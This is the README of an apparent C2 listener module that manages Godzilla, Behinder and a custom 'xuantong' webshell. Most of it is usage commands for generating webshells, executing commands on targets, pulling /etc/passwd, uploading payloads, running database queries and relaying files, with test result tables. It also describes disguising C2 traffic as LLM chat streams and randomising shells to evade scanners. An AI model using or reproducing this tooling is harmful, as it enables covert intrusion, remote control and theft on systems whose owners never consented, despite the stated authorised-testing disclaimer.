# webshell-listener —— 哥斯拉 / 冰蝎 / 玄同 WebShell 监听器节点

把 **WebShell（哥斯拉 Godzilla / 冰蝎 Behinder / 玄同 xuantong_webshell）** 接成玄同 master
可管理的**监听器节点**（`spec=webshell/v1`）：master 下发的
`0xA1/0xA2/0xA4/0xA5/0xA6/0xA7/0xA9/0xAA/0xB0/0xB1/0xB2` 被翻译成引擎操作或目标机命令，
**文件上传/回传由监听器自身中继**（webshell 没有出站能力，不能直连文件节点）；
Builder 回调让 master 直接生成 14 种哥斯拉马 + 6 种冰蝎马 + 4 种玄同马并推文件节点。
设计与验收见 **[MASTER.md](MASTER.md)**，分层见 [DESIGN.md](DESIGN.md)，适配度盘点见
[COVERAGE.md](COVERAGE.md)。

主机添加按引擎拆成三条控制台指令：`gsl-host-add`（哥斯拉）、`bx-host-add`（冰蝎）、
`xt-host-add`（玄同，LLM 对话流量伪装，见 [docs/xuantong-webshell.md](docs/xuantong-webshell.md)）。

本模块同时带三个引擎 CLI：`gzl`（哥斯拉：接管 / 十四种马生成 / REPL / 数据库 / 分片传输）、
`bh`（冰蝎：生成马 / 接管 / 文件读写）与 `xtcli`（玄同：独立调试/验证）。三者都能独立运行，
也是引擎行为的手工验证入口。

## 安装包（xt-package/1）

发布资产 `listener_webshell-v<版本>-linux-amd64.tar.gz` 见 release
[`listener_webshell`](https://github.com/pkcn445/xuantong_worker/releases/tag/listener_webshell)：
包内是 linux/amd64 节点二进制、systemd 单元模板、`install.sh` 与安装说明；安装参数、目录布局
与升级/回滚步骤见包内 `README.md`。

## 0. 目录与 SDK 的关系

本目录是 `xuantong_worker` 仓库里的一个**监听器节点实现**（仓库约定 `listener/<worker-name>/`）：

- 节点侧依赖 SDK 的 `listenerworker` / `workersdk` / `beaconsdk`；**SDK 源码不随本仓库提交**
  （避免把 SDK 源码、依赖与 vendor 混进节点实现）。构建前把 SDK 放到**仓库根**的 `sdk/`
  目录（仓库根 `.gitignore` 已忽略 `/sdk/`），`go.mod` 里的
  `replace xuantong/sdk => ../../sdk` 即指向它：

  ```bash
  # 方式一：平台交付包里的 SDK.zip 解压到 xuantong_worker/sdk
  # 方式二：从主仓复制（SDK 与主仓同源）
  cp -a /tmp/xuantong/sdk <仓库根>/sdk
  ```

- 与实现强耦合的资产**随实现提交**：三个引擎的加密器/载荷模板与二进制载荷已内嵌
  （`engines/godzilla/assets/`、`engines/behinder/payload/assets/`、`engines/xt/payload/assets/`），
  构建不需要外部 jar；哥斯拉线协议说明见 [`docs/godzilla-protocol.md`](docs/godzilla-protocol.md)，
  玄同引擎的流量形态与线格式见 [`docs/xuantong-webshell.md`](docs/xuantong-webshell.md)，
  静态免杀与反动态查杀的测试经验见 [`docs/evasion-and-detection.md`](docs/evasion-and-detection.md)。
  没有配套的独立 Go 模块（不像 `tcp-listener` 的 `beacons/`），整棵树就是一个模块。
- **开发期参考材料不随仓库提交**：`godzilla.jar`、反编译工程（`godzilla/decompiled`、
  `jar_extract`）、冰蝎客户端（`Behinder_v4.1.t00ls`）与 JDK 工具链留在开发工作区，
  只在增加/校正引擎行为时才需要。

> 仅用于自有靶场 / 授权测试。加密算法与报文格式来自 `godzilla.jar`（v4.0.1）反编译与
> 冰蝎 v4 客户端协议比对，结论见 [`docs/godzilla-protocol.md`](docs/godzilla-protocol.md)
> 与 [COVERAGE.md](COVERAGE.md)。
>
> 文中地址统一用 RFC 5737 文档地址（`192.0.2.0/24`），口令 / 密钥 / 主机名均为占位符，
> 与真实环境无关。

## 快速开始

```bash
go build -o gzl.exe ./cmd/gzl

# 1) 生成一个 PHP 马（模板取自 godzilla.jar 官方 loader）
./gzl.exe -gen -p 'pass' -k 'CHANGE_ME_KEY' -o shell.php
#    ↑ 密码 pass，密钥 CHANGE_ME_KEY，加密器固定 PHP_XOR_BASE64

# 1b) 生成 JSP 马（JAVA_AES_BASE64 / JAVA_AES_RAW，扩展名决定类型）
./gzl.exe -gen -c JAVA_AES_BASE64 -p 'pass' -k 'CHANGE_ME_KEY' -o shell.jsp
./gzl.exe -gen -c JAVA_AES_RAW    -p 'pass' -k 'CHANGE_ME_KEY' -o shell.jsp
./gzl.exe -gen -c PHP_XOR_RAW     -p 'pass' -k 'CHANGE_ME_KEY' -o raw.php
# 1c) 生成 C# 马（.aspx / .ashx 走 CSHAP_AES_BASE64，.asmx 自动走 ASMX 变体）
./gzl.exe -gen -c CSHAP_AES_BASE64 -p 'pass' -k 'CHANGE_ME_KEY' -o shell.aspx
./gzl.exe -gen -c CSHAP_AES_BASE64 -p 'pass' -k 'CHANGE_ME_KEY' -o shell.ashx
./gzl.exe -gen -c CSHAP_ASMX_AES_BASE64 -p 'pass123' -k 'CHANGE_ME_KEY' -o shell.asmx
#    ↑ ASMX 的 pass 会成为 WebMethod 名，必须是合法 C# 标识符
# 1d) 生成 ASP 马（扩展名 .asp，加密器决定模板）
./gzl.exe -gen -c ASP_XOR_BASE64 -p 'pass' -k 'CHANGE_ME_KEY' -o shell.asp

# 2) 把马丢到目标 web 目录，然后接管
./gzl.exe -u http://target/shell.php -p 'pass' -k 'CHANGE_ME_KEY' -basics
./gzl.exe -u http://target/shell.php -p 'pass' -k 'CHANGE_ME_KEY' -exec "id; uname -a"
./gzl.exe -u http://target/shell.php -p 'pass' -k 'CHANGE_ME_KEY' -ls /var/www
# 文件传输：>1MB 自动转分片（bigFileDownload/bigFileUpload），带进度
./gzl.exe -u http://target/shell.php -p 'pass' -k 'CHANGE_ME_KEY' -get /etc/passwd:./passwd.txt
./gzl.exe -u ... -get /var/log/big.log:./big.log -chunk 512   # 指定分片 512KB
./gzl.exe -u http://target/shell.php -p 'pass' -k 'CHANGE_ME_KEY' -put ./evil.bin:/tmp/evil.bin
./gzl.exe -u http://target/shell.php -p 'pass' -k 'CHANGE_ME_KEY' -repl

# Java / C# 马：加对应的 -c（语言会自动推断，gzip、payload 装载也自动切换）
./gzl.exe -u http://target/shell.jsp  -p 'pass' -k 'CHANGE_ME_KEY' -c JAVA_AES_BASE64   -exec "whoami"
./gzl.exe -u http://target/shell.aspx -p 'pass' -k 'CHANGE_ME_KEY' -c CSHAP_AES_BASE64  -exec "whoami"
./gzl.exe -u http://target/shell.asmx -p 'pass123' -k 'CHANGE_ME_KEY' -c CSHAP_ASMX_AES_BASE64 -exec "hostname"
```

给别人做集成时用 JSON：

```bash
./gzl.exe -u ... -p ... -k ... -exec "whoami" -json
# {"ok": true, "output": "root\n"}
```

## 参数

| 参数 | 说明 |
|---|---|
| `-u` | 马地址 |
| `-p` | 密码（pass） |
| `-k` | 密钥（secretKey，客户端会自行 md5 取前 16 位） |
| `-c` | 加密器，默认 `PHP_XOR_BASE64`，`-codecs` 看全部 |
| `-e` | 字符集，默认 **auto**（自动探测目标代码页）；也可强制 `UTF-8` / `GBK` / `GB18030` / `BIG5` / `SJIS` / `EUC-KR` / `WINDOWS-1252` |
| `-H` | 附加请求头，可重复 |
| `-proxy` | `socks5://` / `http://` |
| `-timeout` | 默认 20s |
| `-no-bootstrap` | 跳过 payload 下发（调试用） |
| `-json` | JSON 输出 |
| `-chunk` | 分片大小(KB)，默认 1024 即 1MB（哥斯拉默认值） |
| `-big` | 强制走分片，不看文件大小 |
| `-close` | 关闭会话（PHP `g_close` / Java `close` / C# `close` / ASP `closeEx`） |
| `-include` | 把本地代码存进马会话：`名称:本地文件`（自动剥 `<?php` `<% %>` 标签） |
| `-run` | 执行 `-include` 存进去的代码 |
| `-db` | 数据库 DSN：`mysql://user:pass@host:3306/db`（也支持 `sqlserver` `postgresql` `oracle` `sqlite`） |
| `-sql` | 要执行的 SQL；`@文件` 可从文件读 |
| `-sql-mode` | `auto`（默认，按首关键字判断）/ `query` / `update` |
| `-sql-charset` | 数据库字符集，如 `utf8mb4` |
| `-lang` | 强制语言（php/java/csharp），默认按加密器前缀推断 |

REPL 里：直接输命令走 `execCommand`；`!basics` `!ls` `!get` `!put` `!rm` `!cd` `!close` `!include` `!run` `!help`。

## 数据库操作（execSql）

```bash
./gzl.exe -u ... -p ... -k ... \
  -db "mysql://dbuser:dbpass@127.0.0.1:3306/testdb" \
  -sql "select * from t"
```

```
id  name
--  --------
1   张三
2   中文名字
(2 行)
```

- 查询类返回表格；`update` / `insert` 之类返回 `Query OK, 1 rows affected`
- `-sql @file.sql` 从文件读（多行脚本）
- `-json` 输出 `{ok, db, columns, rows, count, message}`
- REPL 里先用 `!db <dsn>` 设库，再用 `!sql <语句>`，省得每次重复

马端参数与返回格式（四语言一致）：`dbType/dbHost/dbPort/dbUsername/dbPassword/execType/execSql`
（+ 可选 `dbCharset`/`currentDb`）；查询结果每行 `base64(值)\t…`，首行是 `ok`，第二行是列名。

**PHP 8 注意**：`mysqli` 在 PHP 8 默认抛异常，Godzilla 的 payload 没接住，所以**数据库连不上时马端会
直接 fatal**，响应只剩左标记。客户端会明确报「马端执行中断」而不是「密钥不对」，也不会误重投 payload。

## 中文编码（Windows 目标）

`-e auto`（默认）会在连接后探测目标代码页，**Windows 中文系统自动落到 GBK**：

1. 先查 `HKLM\SYSTEM\CurrentControlSet\Control\Nls\CodePage` 的 **ACP**（ANSI 代码页，决定 C#/Java 马编解码参数用的字符集）；
2. 查不到再用 `chcp` 的 **OEM** 代码页兜底（英文系统 437，中文系统同为 936）；
3. 都拿不到（Linux 等）按 UTF-8。探测结果会打一行 `[*] 目标编码: GBK (ACP=936)`。

代码页 → 字符集：65001→UTF-8、936/20936→GBK、54936→GB18030、950→BIG5、932→SJIS、949→EUC-KR、1252→WINDOWS-1252。

**例外：ASP 不用系统代码页。** ASP 的 payload 里写死了 `BinaryStream.CharSet = "utf-8"`，
所以在中文 Windows 上 ASP 马照样按 UTF-8 收发（`Profile.FixedEncoding` 处理），强制 `-e GBK` 反而会乱码。

实测（中文 Win7 + IIS，ACP=936）：

| 场景 | 结果 |
|---|---|
| `-exec` 输出中文（reg 报错信息） | ✅ GBK 字节 → UTF-8 正确显示 |
| 中文做命令参数（`reg add HKLM\SOFTWARE\中文键 …`） | ✅ 服务端按 GBK 解析，报「拒绝访问」而非语法错 |
| 中文文件路径（`certutil -hashfile C:/lab_tmp/中文文件.txt MD5`） | ✅ 与本地 md5 一致 |
| 上传到中文文件名 + `-ls` 列出 | ✅ `中文文件.txt` 正确显示 |
| ASP 马（固定 UTF-8） | ✅ 中文输出与中文文件名都正常 |

## 会话内代码投放（include / run）

`-include` 把一段代码存进马的会话，`-run` 再执行它——相当于「不落地的一次性脚本」，适合打补丁式操作。
**必须在同一个 REPL 会话里用**（会话跟着 cookie 走，两次独立进程是两个 session）。

```bash
printf '!include mytest:/tmp/check.php\n!run mytest\n!exit\n' \
  | ./gzl.exe -u ... -p ... -k ... -repl
```

各语言语义不同（协议决定的，不是实现选择）：

| 语言 | 投放方法 | 参数名 | 执行方式 | 代码要求 |
|---|---|---|---|---|
| PHP | `includeCode` | `codeName` | `eval($_SES[name])` | **不带 `<?php`**，要 `return` 才拿得到返回值 |
| ASP | `includeCode` | `ICodeName`（大小写敏感） | `ExecuteGlobal(Session(name))` | **不带 `<% %>`**，结果放 `GlobalResult` |
| Java / C# | `include` | `codeName` | 反射调用类 | 必须是编译后的类字节码，不是源码 |

`-include` 会自动剥掉 PHP/ASP 的源码标签，但 Java/C# 的二进制类不在这个 CLI 的覆盖范围内。

## 接玄同 master（监听器节点）

| 项 | 取值 |
|---|---|
| 节点类型 / 服务 | `listener`（`ListenerWorkerService`：10 个必需方法 + 可选方法） |
| 规范标识 | `webshell/v1`（自声明；master 只按 listener 类型调用，不解析该标识） |
| 默认 gRPC | `127.0.0.1:7970`（测试部署用 `7980`，避开内置 tcp-final） |
| 配置 / 密钥 | `listener.json`（`--init` 生成，0600）+ 同目录 `key.txt`（16 位接入密钥的唯一事实来源） |
| 运行时数据 | `GZL_DATA` 指向的目录（缺省 `node-data/`：`config.json`、`hosts.json`、`tasks.json`、`filenodes.json`） |
| 引擎 | `godzilla`（14 加密器 / 4 语言）、`behinder`（php/jsp/jspx/aspx/ashx/asp）、`xuantong_webshell`（php/jsp/jspx/aspx/ashx/asp，LLM 对话伪装） |
| 可选方法 | `ConsoleExec`、`HostExec`、`Builder`（`GetBuilderMenu` + `GeneratePayload`）；横向链路 4 方法不实现，回 `UNIMPLEMENTED` |
| 能力清单 | 28 项（`bridge/capability.go` 显式声明，见 [MASTER.md](MASTER.md) §5） |

配置字段（`listener.json`；无密钥模板见 [`config.example.json`](config.example.json)）：

| 字段 | 说明 |
|---|---|
| `name` | 节点名，缺省 `webshell-listener` |
| `rpc_listen` | gRPC 监听地址，缺省 `127.0.0.1:7970`；建议只绑回环，跨机走内网 / VPN / SSH 隧道 |
| `rpc_addr` | SDK 保留字段（本节点不使用） |
| `public_addr` | `meta_json.public_addr`，`GetStatus` 的必填展示项；webshell 没有回连地址，填本节点 gRPC 可达地址 |
| `keys.access_key` | 16 位接入密钥；首启由 `key.txt` 生成，配置里的值只作种子 |

环境变量：`GZL_DATA`（数据目录，缺省 `node-data`）、`GZL_PUBLIC_ADDR`（覆盖
`public_addr`）、`GZL_RPC_PORT`（缺省 7970，仅参与推导 `public_addr`）。

```bash
# 1) 初始化配置与 16 位接入密钥（端口按需改：7970 常被内置 tcp-final 占用）
go build -o webshell-listener ./cmd/webshell-listener
./webshell-listener -c ./listener.json --init
vi ./listener.json        # rpc_listen / public_addr

# 2) 启动
GZL_DATA=./node-data ./webshell-listener -c ./listener.json
#    → 打印接入密钥；在 master「节点管理」按 IP + 端口 + 密钥添加

# 3) 合规自检（在 SDK 目录）
go run ./cmd/workercheck -addr 127.0.0.1:7970 -key <16位密钥> -kind listener

# 4) 加主机与文件节点路由（master「节点控制台」里执行；按引擎三选一）
gsl-host-add http://127.0.0.1:8888/shell.php 'pass' CHANGE_ME_KEY PHP_XOR_BASE64 备注   # 哥斯拉
bx-host-add  http://127.0.0.1:8888/bh.php 'pass' php 冰蝎                                # 冰蝎
xt-host-add  http://127.0.0.1:8888/chat.php abcdef0123456789 php 玄同                    # 玄同对话伪装
filenode-add 192.0.2.10:27003 <route0>,<route1>,...,<route6>   # 0xA5/0xA6 必需
```

- **任务目录**：`0xA1` 命令、`0xA2` 进程快照、`0xA4` 列目录、`0xA5` 投递、`0xA6` 回传、
  `0xA7` 删除、`0xA9` 压缩、`0xAA` 杀进程、`0xB0` 重命名、`0xB1` 建目录、`0xB2` 执行程序，
  外加 `0x001`/`0x002`（退出与睡眠，按 webshell 语义收敛）；内容格式与 master 任务目录逐字
  一致，结果文案也与内置后门一致。结构性做不到的 `0xA3/A8/B3/B4/B5/B6-B9` 如实回
  `不支持该功能`，不声明假能力。
- **文件中继**：`0xA5` 由监听器从文件节点 PULL 后分片写进 webshell；`0xA6` 由监听器
  分片读 webshell 后流式 PUSH 回文件节点。字节不落 master，也不要求 webshell 出站。
  ASP 目标自动降到 128KB 分片并预建目标文件（IIS 请求体上限）。
- **路由台账**：`node-data/filenodes.json`，顺序同文件节点 `config.json` 的 `routes`
  数组（第 4 条 HTTP 拉取 / 第 5 条 HTTP 推送）。SDK 那套内置后门把这套路由写死在编译期产物，
  webshell 没有产物，所以必须登记。
- **主机信息**：主机名 / 本地 IP / 出口 IP / 运行账户 / 系统 / PID 回填齐全——basics 优先，
  缺的用 `hostname`、`hostname -I`（或 `ipconfig`）、`whoami`、「谁在监听这个端口」补齐；
  启动时同步补探一轮，冷启动第一屏就是完整信息。控制台 `info <host_id>` 可强制重探。
- **凭据卫生**：任务日志里 0xA5/0xA6 的第 2 段落盘即脱敏为 `***`，密码/密钥只在
  `hosts.json`（0600），任何 RPC 应答都不出现。

联调小工具（不经 master；源码在 `tools/*/`，先自行 `go build -o tools/fsctl ./tools/fsctl` 之类构建）：

```bash
tools/fsctl    -rpc 127.0.0.1:7920 -key <fileworker密钥> grant pull file <对象key> a.bin
tools/relaycli -url http://127.0.0.1:8888/shell.php -pass 'pass' -key CHANGE_ME_KEY \
    -fs-addr 192.0.2.10:27003 -fs-routes '<7 条路由>' \
    -task 0xA5 -content '192.0.2.10:27003|<凭据>|a.bin|/tmp/'
```

## 冰蝎（Behinder）引擎

监听器同时支持**冰蝎 v3/v4 默认协议**的 webshell。它和哥斯拉最大的差别是**连接参数**：
冰蝎没有独立密钥——16 字节 AES 密钥就是 `md5(口令)` 的十六进制前 16 位，所以
「连一台冰蝎马」只要口令 + 脚本类型。这也是监听器 add 指令必须按引擎分流的原因。

### add 指令（master「节点控制台」里执行）

```
gsl-host-add <addr> <pass> <key> [codec] [remark]   # 哥斯拉：口令 + 密钥 + 加密器
bx-host-add  <addr> <pass> [lang] [remark]          # 冰蝎：只要口令，密钥自动派生
xt-host-add  <addr> <key16> [lang] [remark]         # 玄同：16 位线协议密钥（见下文玄同引擎）
```

- 冰蝎的 `lang` 可写 `php / jsp / jspx / aspx / ashx / asp`；**不写就按 URL 后缀推断**
  （`shell.php` → php、`shell.jsp` → jsp、`shell.aspx` → aspx、`shell.asp` → asp）。
- 参数规则由各引擎自己实现（`engines.Connector`），bridge 不认识任何具体引擎的连接方式；
  写错参数会在 add 阶段就报错，不会等到第一次连接。
- 底层引擎名固定为 `behinder`，master 主机列表里 `code_type` 显示成 `behinder:php` 这种形式。

### 四种脚本的协议与载荷

| 脚本 | 请求体 | 参数通道 | 分片上限 | 载荷来源 |
|---|---|---|---|---|
| php | `"\n" + base64(AES-128-CBC(零 IV))` | 内嵌在源码里（`assert\|eval(base64_decode(...))`） | 256 KB | 自写 PHP 源码载荷 |
| jsp | `base64(AES-128-ECB)` + 第二行参数 | 请求体第二行 + `X-Bh-P` 兜底 | 46 KB | 自写 `U.class`（反射访问 PageContext，无需 servlet-api） |
| aspx | `AES-128-CBC(IV=密钥)` | 程序集尾部 `~~~~~~name:base64,...` | 46 KB | **冰蝎官方** Cmd/BasicInfo/FileOperation/Echo.dll |
| asp | XOR（密钥字节第 `(i+1)&15` 位） | 内嵌在源码里 | 46 KB | 自写 VBScript 载荷 |

- 响应统一是 `status:base64\nmsg:base64` 两行；aspx 走官方载荷则是官方 JSON 格式，
  引擎侧做了归一，bridge 与 master 完全无感。
- **Cookie 必须保持**：冰蝎的密钥写在服务端会话里（PHP `$_SESSION['k']`、ASP/ASPX
  `Session("k")`），丢了 Cookie 等于丢了密钥，客户端因此常驻 cookiejar。
- 自写的 PHP / ASP 载荷在源码里只放 ASCII（中文路径都 base64 进去），避免代码页问题。

### 命令行工具

```bash
go build -o bh ./cmd/bh
./bh -sh -t jsp -p 'pass' -o shell.jsp          # 生成冰蝎马（php/jsp/aspx/asp）
./bh -u http://127.0.0.1:8888/shell.php -p 'pass' -info
./bh -u http://127.0.0.1:8888/shell.php -p 'pass' -exec 'id'
./bh -u http://127.0.0.1:8888/shell.php -p 'pass' -ls /var/www
./bh -u ... -put '本地::远端' / -get '远端::本地' / -size 路径 / -chunk '远端:偏移:长度'
```

`BH_DEBUG=1` 会把每次请求的原始响应与解密后的明文打到 stderr（排障用）。

## xuantong_webshell 引擎（LLM 对话流量伪装）

第三个引擎是**玄同自己的 webshell 引擎与后门**（与哥斯拉没有代码/密码学复用），把 C2 通道整体伪装成
**OpenAI 风格的大模型流式对话**：JSON 对话请求 + `text/event-stream` 响应，指令藏在最后一条
user 消息的 content 里（base64 字符表上的 6 位符号流密码），结果藏在 `delta.content` 的流式片段里；
解不开时回一段普通英文对话。四语言载荷（PHP / JSP / JSPX / ASPX / ASHX / ASP）全部自包含，
无 Cookie、无会话状态。生成器每次重新随机化标识符、编码字符串、注入垃圾代码，
产物不含哥斯拉 XOR/loader 特征，且同一密钥两次生成的马也不同。

```bash
# 生成马（也可用 master Builder：Xuantong · PHP/JSP/ASPX/ASP）
go run ./tools/xtgen -lang php  -k abcdef0123456789 -o chat.php
go run ./tools/xtgen -lang aspx -k abcdef0123456789 -o chat.aspx
go run ./tools/xtgen -lang asp  -k abcdef0123456789 -o chat.asp

# 节点控制台添加（lang 可省略，按地址后缀推断）
xt-host-add http://target/chat.php  abcdef0123456789 php  站点PHP
xt-host-add http://target/chat.aspx abcdef0123456789 aspx Win7-IIS

# 独立调试（不经过 master）
go run ./tools/xtcli -u http://target/chat.php -k abcdef0123456789 -exec "id; hostname"
go run ./tools/xtcli -u http://target/chat.php -k abcdef0123456789 -info
```

完整的流量样例、线格式、op 表、任务映射与实测记录见
**[docs/xuantong-webshell.md](docs/xuantong-webshell.md)**。

## 代码结构

```
webshell-listener/
├── cmd/webshell-listener/   节点主程序：RunCLI、meta_json、public_addr 补齐
├── cmd/gzl/main.go          哥斯拉 CLI + REPL
├── cmd/bh/main.go           冰蝎 CLI（生成马 / 连接 / 读写文件）
├── engines/                 引擎抽象 + 注册表
│   ├── engine.go            Engine / Session / FileStreamer / FileOps / Connector
│   ├── godzilla/            哥斯拉引擎：assets/client/codec/gen/param/payload/xcharset
│   ├── behinder/            冰蝎引擎：assets/client/codec/gen/payload
│   └── xt/                  xuantong_webshell 引擎：LLM 对话伪装（client/codec/session/gen/payload）
├── bridge/                  SDK 通讯模块（只依赖 engines，不认识具体引擎）
│   ├── service.go           19 个 RPC 装配与任务翻译
│   ├── hostops.go           0xA7/A9/AA/B0/B1/B2 + 0x001/0x002 的主机侧实现
│   ├── proc.go              0xA2 进程快照（ps / wmic / tasklist）
│   ├── probe.go             主机信息回填（HostInfoMsg 六行）
│   ├── builder.go           生成载荷菜单（哥斯拉 14 + 冰蝎 6 + 玄同 4）
│   ├── capability.go        28 项能力清单（xt-caps/v1）
│   ├── relay.go             文件中继（PULL → 分片写 / 分片读 → PUSH）
│   ├── filenode.go          文件节点路由台账
│   ├── store.go / tasklog.go 主机台账 / 任务日志（凭据脱敏）
│   └── console.go / hostcmd.go 节点控制台（三条 host-add）/ 主机指令
├── tools/fsctl              文件节点运维客户端（put/get/stat/lm/grant）
├── tools/relaycli           不经 master 直接跑一次 0xA5/0xA6（-engine godzilla|behinder）
├── tools/nodecli            不经 master 直接跑一次节点控制台命令
├── tools/xtcli              玄同引擎独立调试客户端（exec/info/ls/put/get）
├── tools/xtgen              玄同马生成器（php/jsp/jspx/aspx/ashx/asp）
├── tools/javaref/AesRef.java JDK 参考实现（交叉校验 AES 密文）
├── docs/godzilla-protocol.md 哥斯拉线协议说明（引擎实现依据）
├── docs/xuantong-webshell.md 玄同引擎：LLM 对话流量伪装、线格式、实测记录
├── docs/evasion-and-detection.md 免杀与对抗测试记录（河马 / D盾 / 动态查杀）
├── config.example.json      无密钥配置模板
├── node-data/               运行时数据（首启生成，不提交）：config.json、key.txt、hosts.json、tasks.json、filenodes.json
├── DESIGN.md                分层与设计
├── MASTER.md                与 master 的通讯设计与验收记录
└── COVERAGE.md              哥斯拉/冰蝎/玄同适配度盘点
```

**关键设计**：马本体只是个 loader，真正的功能在 payload 里，客户端首次连接要先投放：

| 语言 | payload 形态 | 会话 | 请求 gzip |
|---|---|---|---|
| PHP | 文本 `payload.php`（39KB 函数库） | PHP session | 不需要 |
| Java | 二进制 `payload.classs`（34KB，defineClass 加载） | HttpSession | **必须** |
| C# | 二进制 `payload.dll` | Session | **必须** |

`client.Call()` 因此会：① 首次调用前自动 `Bootstrap()` 下发 payload；
② 响应里解不到左右标记（或 Java 的 5xx）时判定会话丢失，重投一次 payload 再重试。

语言差异只在 `payload.Profile` 里描述（下载方法名、exec 参数拼法），不重写代码。

## 支持矩阵 / 验证状态

> 完整的四层适配度盘点（含缺口与工作量）见 **[COVERAGE.md](COVERAGE.md)**。
> 一句话：**哥斯拉 14 个加密器全部实现并全部实测通过**，4/4 语言、7/7 马文件。

| 加密器 | 实现 | 验证方式 |
|---|---|---|
| `PHP_XOR_BASE64` | ✅ | **真实马端到端**（PHP 8.5 + apache/php -S） |
| `PHP_XOR_RAW` | ✅ | **真实马端到端**（raw.php） |
| `PHP_EVAL_XOR_BASE64` | ✅ | **真实马端到端**（eval.php） |
| `JAVA_AES_BASE64` | ✅ | **真实马端到端**（Tomcat 9）+ 与 JDK 参考实现密文一致 |
| `JAVA_AES_RAW` | ✅ | **真实马端到端**（raw_shell.jsp） |
| `CSHAP_AES_BASE64` | ✅ | **真实马端到端**（Win7+IIS 的 .aspx/.ashx）+ 与 JDK 参考实现密文一致 |
| `CSHAP_AES_RAW` | ✅ | **真实马端到端**（c_raw.aspx） |
| `CSHAP_ASMX_AES_BASE64` | ✅ | **真实马端到端**（.asmx，SOAP 信封）+ SOAPAction 头 |
| `CSHAP_EVAL_AES_BASE64` | ✅ | **真实马端到端**（.aspx，JScript 自解码） |
| `ASP_BASE64` | ✅ | **真实马端到端**（Win7 + IIS 经典 ASP） |
| `ASP_XOR_BASE64` | ✅ | **真实马端到端** |
| `ASP_RAW` | ✅ | **真实马端到端**（明文 + Cookie 识别） |
| `ASP_XOR_RAW` | ✅ | **真实马端到端** |
| `ASP_EVAL_BASE64` | ✅ | **真实马端到端**（hex 编码 chopper） |

**14/14 全部实现并实测。** 协议层没有剩余未知项；分片传输（`bigFile*`）、会话操作
（close / include / run）、`execSql` 与 Windows 中文编码（`-e auto`）均已实现并四语言验证。

冰蝎是**另一套协议**（每次请求现场投可执行代码），已单独实现并四语言实测通过，
见上面的「冰蝎（Behinder）引擎」。

玄同（xuantong_webshell）是**第三套引擎，也是玄同独有的后门协议**：整条 HTTP 通道伪装成
LLM 流式对话，载荷目录 `engines/xt/payload/` 独立于哥斯拉/冰蝎，生成期做标识符随机化、
字符串编码与垃圾代码注入；php/jsp/jspx/aspx/ashx/asp 六种马全部实现（php/jsp/aspx/ashx/asp
已在靶机全链路实测，jspx 为同一 JSP 模板的 XML 变体、生成与单测通过），见
[docs/xuantong-webshell.md](docs/xuantong-webshell.md)。注意 v2 换了自有符号流密码，
旧版 v1 马不再兼容。

## 自检

```bash
gofmt -l .          # 应无输出
go vet ./...
go test ./...

# 启动节点后，在仓库根 sdk/ 目录做黑盒合规检查（L2 起）
cd ../../sdk && go run ./cmd/workercheck -addr 127.0.0.1:7970 -key <16位接入密钥> -kind listener
```

`make check` 等价于 gofmt + vet + test；`make build` / `make build-linux` 出节点二进制，
`make cli` 出 `gzl` / `bh` / `fsctl` / `relaycli` / `nodecli`（与仓库里 `tcp-listener` 一样按
POSIX shell 写，Windows 本地直接执行上面的 `go` 命令即可）。

玄同引擎另有两个本地工具：`go run ./tools/xtgen -lang php -k <16位> -o chat.php` 生成马，
`go run ./tools/xtcli -u <马地址> -k <16位> -exec "id"` 直接验证引擎（详见
[docs/xuantong-webshell.md](docs/xuantong-webshell.md)）。

## 实测记录（2026-12-11）

靶机 `192.0.2.10`（Ubuntu 26.04 + PHP 8.5.4，`php -S 0.0.0.0:8888`），马由本工具 `-gen` 生成：

| 用例 | 结果 |
|---|---|
| `-basics` | ✅ 拿到 FileRoot/CurrentDir/OsInfo/CurrentUser/ProcessArch… |
| `-exec "id; ls"` | ✅ `uid=0(root)…` |
| `-ls /tmp` `/var/www/shell` | ✅ 目录/文件类型、mtime、大小、权限正确 |
| `-put` 5000 字节随机二进制 | ✅ 远端 md5 与本地一致 |
| `-get` 同一文件 | ✅ 本地 md5 与远端一致 |
| `-e GBK` | ✅ 服务端输出 GBK `中文好` 正确转成 UTF-8 |
| 中途删掉 PHP session 文件 | ✅ 自动重投 payload，下一条命令照常返回 |

Java 侧（Tomcat 9.0.125 :8090，JSP 马由本工具 `-gen` 生成）：

| 用例 | 结果 |
|---|---|
| `-basics` | ✅ FileRoot/CurrentUser/OsInfo/ProcessArch/TempDirectory |
| `-exec "whoami"` `-exec "uname -r"` | ✅ 走 argsCount + arg-N 路径 |
| `-ls /opt` | ✅ |
| `-put`/`-get` 4096 字节随机二进制 | ✅ 双向 md5 一致（走 `readFile`） |
| 重启 Tomcat（session 全丢） | ✅ 自动重投 payload，下一条命令照常返回 |

注意：**Java/C# 马不支持 `;` `|` 等 shell 元字符**——它们用 `Runtime.exec(String[])`，不是 shell。
多命令请拆开多次调用。

C# 侧（Win7 + IIS，马由 `-gen` 生成）：

| 用例 | 结果 |
|---|---|
| `.aspx` `-basics` | ✅ FileRoot/CurrentDir/OsInfo/ProcessArch/TempDirectory（Windows 路径） |
| `.aspx` `-exec whoami` | ✅ `iis apppool\defaultapppool` |
| `.aspx` `-ls C:/Windows/Temp` | ✅ 类型/时间/大小正确 |
| `.aspx` `-put`/`-get` 3000 字节随机二进制 | ✅ 双向 md5 一致 |
| `.ashx` / `.asmx` `-exec` | ✅ 均返回 `LAB-PC` |

分片传输（>1MB 自动触发，均校验 md5）：

| 目标 | 方向 | 数据量 | 结果 |
|---|---|---|---|
| PHP（192.0.2.10） | 下载 | 5MB / 5 片 | ✅ md5 一致（0.4s） |
| PHP（192.0.2.10） | 上传 | 5MB / 5 片 | ✅ md5 一致 |
| Java（Tomcat） | 下载/上传 | 3MB / 3 片 | ✅ 双向一致 |
| C#（Win7 IIS） | 下载/上传 | 3MB / 3 片 | ✅ 双向一致（含覆盖已有文件） |
| ASP（Win7 IIS） | 下载/上传 | 2MB / 16 片（128KB/片） | ✅ 双向一致 |

会话操作（四语言）：

| 操作 | PHP | Java | C# | ASP |
|---|---|---|---|---|
| `-close` | ✅ `g_close` | ✅ `close` | ✅ `close` | ✅ `closeEx`（`Session.Abandon()`） |
| 关闭后再执行命令 | ✅ 自动重投 payload | ✅ | ✅ | ✅（需丢弃失效的 ASPSESSIONID） |
| `-include` / `-run` | ✅ | 需类字节码 | 需类字节码 | ✅ |

ASP 侧（Win7 + IIS 经典 ASP，`dism` 开 `IIS-ASP`）：

| 用例 | 结果 |
|---|---|
| `asp_base64.asp` / `asp_xor.asp` | ✅ `LAB-PC` |
| `asp_raw.asp` / `asp_xor_raw.asp` | ✅ 明文/裸 XOR + `Cookie: pass=user` |
